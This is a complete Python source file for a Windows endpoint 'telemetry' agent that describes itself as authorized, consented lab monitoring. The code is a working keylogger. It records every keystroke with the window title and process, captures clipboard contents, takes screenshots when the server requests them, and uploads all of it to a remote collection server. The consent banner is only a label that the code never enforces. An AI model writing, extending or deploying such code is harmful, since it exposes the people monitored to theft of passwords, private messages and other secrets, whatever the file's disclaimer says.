#!/usr/bin/env python3
"""
Endpoint telemetry agent  (AUTHORIZED MONITORING USE ONLY)
==========================================================

tracehost — endpoint keystroke / clipboard / active-window telemetry agent.

This agent is sanctioned monitoring software for isolated test environments
where every monitored user has been informed and has consented. It is NOT
stealthware: it does not hide from Task Manager or antivirus, it does not
evade detection, and it writes a clearly-labelled authorization banner to
its own log on startup.

What it captures:
  * every key the user types, with a timestamp
  * the active window TITLE and the PROCESS NAME it was typed in
    (window title usually reveals the site/app, e.g.
     "Inbox - Gmail - Google Chrome")
  * the machine name and the logged-in Windows user

How it stores data (so nothing is lost):
  1. writes every record to a LOCAL log file first (JSON lines)
  2. a background thread uploads un-sent records to the collection server
     on an interval; if the server is unreachable the records stay local
     and are retried later.

Dependencies: pynput, psutil, requests  (see requirements.txt)
Target: Windows (packaged to a single .exe with PyInstaller).
"""

import os
import sys
import json
import time
import queue
import socket
import getpass
import argparse
import threading
import datetime

import requests
import psutil
from pynput import keyboard

# ---------------------------------------------------------------------------
# CLI (overrides env vars and defaults)
# ---------------------------------------------------------------------------
_parser = argparse.ArgumentParser(description="LabMonitor authorized agent")
_parser.add_argument("--server", help="collection server URL, e.g. http://192.168.1.10:8000")
_parser.add_argument("--token",  help="shared ingest token")
_parser.add_argument("--name",   help="preferred device display name (first ping only)")
_parser.add_argument("--config", help="path to agent.conf (key=value per line)")
_args, _ = _parser.parse_known_args()


def _load_conf(path):
    """Simple key=value loader. Blank/comment lines ignored. Values can be quoted."""
    out = {}
    try:
        with open(path, "r", encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                if "=" not in line:
                    continue
                k, v = line.split("=", 1)
                v = v.strip().strip('"').strip("'")
                out[k.strip().upper()] = v
    except OSError:
        pass
    return out


# Pick a default conf path: next to agent.py
_default_conf = os.path.join(os.path.dirname(os.path.abspath(__file__)), "agent.conf")
_conf = _load_conf(_args.config or _default_conf)

# ---------------------------------------------------------------------------
# CONFIG -- priority: CLI arg > agent.conf > env var > default
# ---------------------------------------------------------------------------
SERVER_URL      = _args.server or _conf.get("SERVER") or os.environ.get("KL_SERVER_URL", "http://127.0.0.1:8000")
INGEST_TOKEN    = _args.token  or _conf.get("TOKEN")  or os.environ.get("KL_TOKEN", "change-me-shared-lab-token")
DEVICE_NAME     = _args.name   or _conf.get("NAME")   or os.environ.get("KL_DEVICE_NAME", "")
# TLS verification: when the server uses a self-signed cert on a LAN, set
# VERIFY=false in agent.conf. For a CA-signed cert leave the default (true).
_verify_raw     = (_conf.get("VERIFY") or os.environ.get("KL_VERIFY", "true")).strip().lower()
VERIFY_TLS      = _verify_raw not in ("false", "0", "no", "off")
if not VERIFY_TLS:
    # Silence per-request InsecureRequestWarning spam when we intentionally
    # skip verification on a self-signed LAN cert.
    try:
        from urllib3.exceptions import InsecureRequestWarning
        import urllib3
        urllib3.disable_warnings(InsecureRequestWarning)
    except Exception:
        pass
UPLOAD_INTERVAL = int(os.environ.get("KL_UPLOAD_INTERVAL", "15"))   # seconds
FLUSH_IDLE      = float(os.environ.get("KL_FLUSH_IDLE", "3.0"))     # flush a line after N s idle
CLIPBOARD_POLL  = float(os.environ.get("KL_CLIPBOARD_POLL", "2.0")) # check clipboard every N s
HEARTBEAT_EVERY = int(os.environ.get("KL_HEARTBEAT_EVERY", "30"))   # heartbeat every N s so dashboard sees agent as online when PC is on but idle
LOG_DIR         = os.environ.get("KL_LOG_DIR", os.path.join(os.environ.get("PROGRAMDATA", "."), "LabMonitor"))
LOG_FILE        = os.path.join(LOG_DIR, "capture.jsonl")
STATE_FILE      = os.path.join(LOG_DIR, "upload_state.json")   # how many lines already uploaded

MACHINE = socket.gethostname()
try:
    USER = getpass.getuser()
except Exception:
    USER = os.environ.get("USERNAME", "unknown")

# ---------------------------------------------------------------------------
# Active-window tracking  (Windows only, via ctypes -- no extra dependency)
# ---------------------------------------------------------------------------
def get_active_window():
    """Return (window_title, process_name) for the foreground window."""
    try:
        import ctypes
        from ctypes import wintypes
        user32 = ctypes.windll.user32
        hwnd = user32.GetForegroundWindow()
        length = user32.GetWindowTextLengthW(hwnd)
        buf = ctypes.create_unicode_buffer(length + 1)
        user32.GetWindowTextW(hwnd, buf, length + 1)
        title = buf.value or "(no title)"

        pid = wintypes.DWORD()
        user32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))
        try:
            proc = psutil.Process(pid.value).name()
        except Exception:
            proc = "unknown.exe"
        return title, proc
    except Exception:
        # Non-Windows (e.g. developing on Linux) -- degrade gracefully.
        return "(window unavailable)", "unknown"


# ---------------------------------------------------------------------------
# Local storage
# ---------------------------------------------------------------------------
_write_lock = threading.Lock()

def ensure_dirs():
    os.makedirs(LOG_DIR, exist_ok=True)

def write_record(rec):
    with _write_lock:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")


# Screenshot capture is optional — if Pillow isn't installed yet, skip gracefully.
try:
    from PIL import ImageGrab
    _CAN_SCREENSHOT = True
except Exception:
    _CAN_SCREENSHOT = False


def _capture_and_upload_screenshot(session, link_ids):
    """Grab the primary screen, downscale, encode JPEG, POST to /ingest-screenshot.
    Called when /ingest told us the previous batch contained a critical alert."""
    if not _CAN_SCREENSHOT:
        print("[LabMonitor] screenshot requested but Pillow isn't installed")
        return
    try:
        import io
        img = ImageGrab.grab(all_screens=False)
        img.thumbnail((1600, 900))  # small enough to upload fast, readable enough to see chats
        buf = io.BytesIO()
        img.convert("RGB").save(buf, format="JPEG", quality=72, optimize=True)
        data = buf.getvalue()
        ts = datetime.datetime.utcnow().isoformat(timespec="seconds")
        params = {"machine": MACHINE, "user": USER, "ts": ts}
        if link_ids:
            params["link_ids"] = ",".join(str(x) for x in link_ids)
        resp = session.post(
            f"{SERVER_URL}/ingest-screenshot",
            headers={"X-Token": INGEST_TOKEN, "Content-Type": "image/jpeg"},
            params=params,
            data=data,
            timeout=12,
            verify=VERIFY_TLS,
        )
        print(f"[LabMonitor] screenshot upload: {resp.status_code} ({len(data)} B)")
    except Exception as e:
        print(f"[LabMonitor] screenshot error: {e}")

def write_banner():
    banner = {
        "type": "banner",
        "ts": datetime.datetime.utcnow().isoformat(timespec="seconds"),
        "machine": MACHINE,
        "user": USER,
        "message": ("AUTHORIZED ENDPOINT-MONITORING AGENT. "
                    "This machine is a sanctioned test system; its users have "
                    "consented to keystroke, clipboard and active-window "
                    "monitoring. Not for use on any other machine or person."),
    }
    write_record(banner)


# ---------------------------------------------------------------------------
# Keystroke capture -> readable "typed lines"
# ---------------------------------------------------------------------------
class LineBuffer:
    """
    Groups keystrokes into human-readable lines. A line is flushed when:
      * Enter is pressed,
      * the active window changes,
      * the user goes idle for FLUSH_IDLE seconds.
    Each flushed line becomes one record with the window/app context.
    """
    def __init__(self, sink):
        self.sink = sink                 # callback(record)
        self.chars = []
        self.started = None
        self.last = None
        self.window = None               # (title, process)
        self.lock = threading.Lock()

    def _flush_locked(self, reason):
        if not self.chars:
            return
        title, proc = self.window or get_active_window()
        rec = {
            "type": "keys",
            "machine": MACHINE,
            "user": USER,
            "window_title": title,
            "process": proc,
            "text": "".join(self.chars),
            "ts_start": self.started,
            "ts_end": self.last,
            "flush_reason": reason,
        }
        self.sink(rec)
        self.chars = []
        self.started = None

    def add(self, text, is_enter=False):
        now = datetime.datetime.utcnow().isoformat(timespec="milliseconds")
        current = get_active_window()
        with self.lock:
            if self.window is not None and current != self.window and self.chars:
                self._flush_locked("window_change")
            self.window = current
            if self.started is None:
                self.started = now
            self.last = now
            if text:
                self.chars.append(text)
            if is_enter:
                self.chars.append("↵")   # visible return symbol
                self._flush_locked("enter")

    def maybe_idle_flush(self):
        with self.lock:
            if self.chars and self.last:
                last = datetime.datetime.fromisoformat(self.last)
                if (datetime.datetime.now() - last).total_seconds() >= FLUSH_IDLE:
                    self._flush_locked("idle")

    def flush_all(self):
        with self.lock:
            self._flush_locked("shutdown")


def _resolve_foreground_char(vk):
    """Translate a virtual-key code to the character it produces under the
    foreground window's keyboard layout (not the hook thread's).
    Returns None for non-character keys or on failure."""
    try:
        import ctypes
        user32 = ctypes.windll.user32

        hwnd = user32.GetForegroundWindow()
        tid = user32.GetWindowThreadProcessId(hwnd, None)
        hkl = user32.GetKeyboardLayout(tid)

        scancode = user32.MapVirtualKeyExW(vk, 0, hkl)

        state = (ctypes.c_ubyte * 256)()
        if user32.GetAsyncKeyState(0x10) & 0x8000:   # Shift
            state[0x10] = 0x80
        if user32.GetAsyncKeyState(0x11) & 0x8000:   # Ctrl
            state[0x11] = 0x80
        if user32.GetAsyncKeyState(0x12) & 0x8000:   # Alt
            state[0x12] = 0x80
        if user32.GetKeyState(0x14) & 1:              # Caps Lock toggle
            state[0x14] = 1

        buf = (ctypes.c_wchar * 4)()
        ret = user32.ToUnicodeEx(vk, scancode, state, buf, 4, 0, hkl)
        if ret >= 1:
            ch = buf.value[:ret]
            if ch and (ch[0].isprintable() or ch[0] == '\t'):
                return ch
    except Exception:
        pass
    return None


def key_to_text(key):
    """Translate a pynput key into (text, is_enter)."""
    # Handle named special keys first (Key enum: enter, backspace, etc.)
    if isinstance(key, keyboard.Key):
        name = key.name
        if name == "enter":
            return "", True
        specials = {
            "space": " ",
            "tab": "\t",
            "backspace": "[BACKSPACE]",
            "delete": "[DEL]",
        }
        if name in specials:
            val = specials[name]
            return (val, False) if isinstance(val, str) else val
        return f"[{name.upper()}]", False

    # Regular key -- resolve using the foreground window's keyboard layout
    vk = getattr(key, "vk", None)
    if vk is not None:
        ch = _resolve_foreground_char(vk)
        if ch is not None:
            return ch, False

    # Fallback to pynput's own character
    try:
        if hasattr(key, "char") and key.char is not None:
            return key.char, False
    except Exception:
        pass
    return f"[{key}]", False


# ---------------------------------------------------------------------------
# Uploader  (local-first, retry-safe)
# ---------------------------------------------------------------------------
def read_upload_offset():
    try:
        with open(STATE_FILE, "r", encoding="utf-8") as f:
            return json.load(f).get("uploaded_lines", 0)
    except Exception:
        return 0

def write_upload_offset(n):
    tmp = STATE_FILE + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump({"uploaded_lines": n}, f)
    os.replace(tmp, STATE_FILE)

def uploader_loop(stop_event):
    session = requests.Session()
    while not stop_event.is_set():
        try:
            offset = read_upload_offset()
            if os.path.exists(LOG_FILE):
                with open(LOG_FILE, "r", encoding="utf-8") as f:
                    lines = f.readlines()
                pending = lines[offset:]
                print(f"[LabMonitor] upload check: {len(lines)} total lines, offset={offset}, {len(pending)} pending")
                if pending:
                    batch = [json.loads(x) for x in pending if x.strip()]
                    payload = {"records": batch}
                    if DEVICE_NAME:
                        payload["preferred_alias"] = DEVICE_NAME
                        payload["machine"] = MACHINE
                    try:
                        resp = session.post(
                            f"{SERVER_URL}/ingest",
                            headers={"X-Token": INGEST_TOKEN},
                            json=payload,
                            timeout=10,
                            verify=VERIFY_TLS,
                        )
                        print(f"[LabMonitor] upload response: {resp.status_code} {resp.text[:200]}")
                        if resp.status_code == 200:
                            write_upload_offset(len(lines))
                            # Server may ask us to capture a screenshot right now
                            # because a critical alert just fired. Do it in the
                            # same thread so it happens within a second or two.
                            try:
                                body = resp.json()
                            except Exception:
                                body = {}
                            if body.get("capture_screenshot"):
                                link_ids = body.get("link_alert_ids") or []
                                _capture_and_upload_screenshot(session, link_ids)
                    except Exception as e:
                        print(f"[LabMonitor] upload failed: {e}")
            else:
                print(f"[LabMonitor] no log file yet: {LOG_FILE}")
        except Exception as e:
            print(f"[LabMonitor] uploader error: {e}")
        stop_event.wait(UPLOAD_INTERVAL)


# ---------------------------------------------------------------------------
# Clipboard monitoring  (detects copy/paste events)
# ---------------------------------------------------------------------------
def get_clipboard_text():
    import ctypes, ctypes.wintypes
    u32 = ctypes.windll.user32
    k32 = ctypes.windll.kernel32
    CF_UNICODETEXT = 13
    u32.OpenClipboard.argtypes = [ctypes.wintypes.HWND]
    u32.OpenClipboard.restype = ctypes.wintypes.BOOL
    u32.CloseClipboard.restype = ctypes.wintypes.BOOL
    u32.GetClipboardData.argtypes = [ctypes.wintypes.UINT]
    u32.GetClipboardData.restype = ctypes.c_void_p
    u32.IsClipboardFormatAvailable.argtypes = [ctypes.wintypes.UINT]
    u32.IsClipboardFormatAvailable.restype = ctypes.wintypes.BOOL
    k32.GlobalLock.argtypes = [ctypes.c_void_p]
    k32.GlobalLock.restype = ctypes.c_void_p
    k32.GlobalUnlock.argtypes = [ctypes.c_void_p]
    k32.GlobalUnlock.restype = ctypes.wintypes.BOOL
    try:
        if not u32.OpenClipboard(None):
            return ""
        try:
            if u32.IsClipboardFormatAvailable(CF_UNICODETEXT):
                h = u32.GetClipboardData(CF_UNICODETEXT)
                if h:
                    p = k32.GlobalLock(h)
                    if p:
                        text = ctypes.wstring_at(p)
                        k32.GlobalUnlock(h)
                        return text
        finally:
            u32.CloseClipboard()
    except Exception as e:
        print(f"[LabMonitor] clipboard read error: {e}")
    return ""

def heartbeat_loop(stop_event):
    """Send a lightweight heartbeat every HEARTBEAT_EVERY seconds. This keeps
    the dashboard showing the agent as 'online' even when the user is on the PC
    but not typing (reading, meeting, watching a video). Without this, the
    'last seen' only updates when a key is pressed or the clipboard changes,
    so a PC that's on but quiet would wrongly appear offline after ~10 minutes."""
    # First heartbeat right away so a freshly-started agent is visible immediately.
    stop_event.wait(2.0)
    while not stop_event.is_set():
        try:
            title, proc = get_active_window()
            now = datetime.datetime.utcnow().isoformat(timespec="milliseconds")
            write_record({
                "type": "heartbeat",
                "machine": MACHINE,
                "user": USER,
                "window_title": title,
                "process": proc,
                "text": "",
                "ts_start": now,
                "ts_end": now,
                "flush_reason": "heartbeat",
            })
        except Exception as e:
            print(f"[LabMonitor] heartbeat error: {e}")
        stop_event.wait(HEARTBEAT_EVERY)


def clipboard_loop(stop_event):
    last_clip = get_clipboard_text()
    print(f"[LabMonitor] clipboard baseline: {len(last_clip)} chars (ignoring current content)")
    while not stop_event.is_set():
        try:
            clip = get_clipboard_text()
            if clip and clip != last_clip:
                last_clip = clip
                title, proc = get_active_window()
                now = datetime.datetime.utcnow().isoformat(timespec="milliseconds")
                rec = {
                    "type": "clipboard",
                    "machine": MACHINE,
                    "user": USER,
                    "window_title": title,
                    "process": proc,
                    "text": clip[:2000],
                    "ts_start": now,
                    "ts_end": now,
                    "flush_reason": "clipboard",
                }
                write_record(rec)
                print(f"[LabMonitor] clipboard captured ({len(clip)} chars)")
        except Exception:
            pass
        stop_event.wait(CLIPBOARD_POLL)


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    ensure_dirs()
    write_banner()

    buf = LineBuffer(sink=write_record)
    stop_event = threading.Event()

    up = threading.Thread(target=uploader_loop, args=(stop_event,), daemon=True)
    up.start()

    cb = threading.Thread(target=clipboard_loop, args=(stop_event,), daemon=True)
    cb.start()
    print("[LabMonitor] clipboard monitoring active")

    hb = threading.Thread(target=heartbeat_loop, args=(stop_event,), daemon=True)
    hb.start()
    print(f"[LabMonitor] heartbeat every {HEARTBEAT_EVERY}s")

    def idle_watch():
        while not stop_event.is_set():
            buf.maybe_idle_flush()
            stop_event.wait(1.0)
    threading.Thread(target=idle_watch, daemon=True).start()

    def on_press(key):
        text, is_enter = key_to_text(key)
        buf.add(text, is_enter=is_enter)

    print(f"[LabMonitor] authorized agent running on {MACHINE} as {USER}")
    print(f"[LabMonitor] local log: {LOG_FILE}")
    print(f"[LabMonitor] server:    {SERVER_URL}")
    try:
        listener = keyboard.Listener(on_press=on_press)
        listener.start()
        if not listener.is_alive():
            print("[LabMonitor] ERROR: keyboard listener failed to start")
            stop_event.set()
            buf.flush_all()
            sys.exit(1)
        print("[LabMonitor] keyboard listener active — press Ctrl+C to stop")
        while listener.is_alive():
            listener.join(timeout=1.0)
    except KeyboardInterrupt:
        print("\n[LabMonitor] stopping…")
    except Exception as e:
        print(f"[LabMonitor] ERROR: {e}")
    finally:
        stop_event.set()
        buf.flush_all()
        try:
            listener.stop()
        except Exception:
            pass


if __name__ == "__main__":
    main()
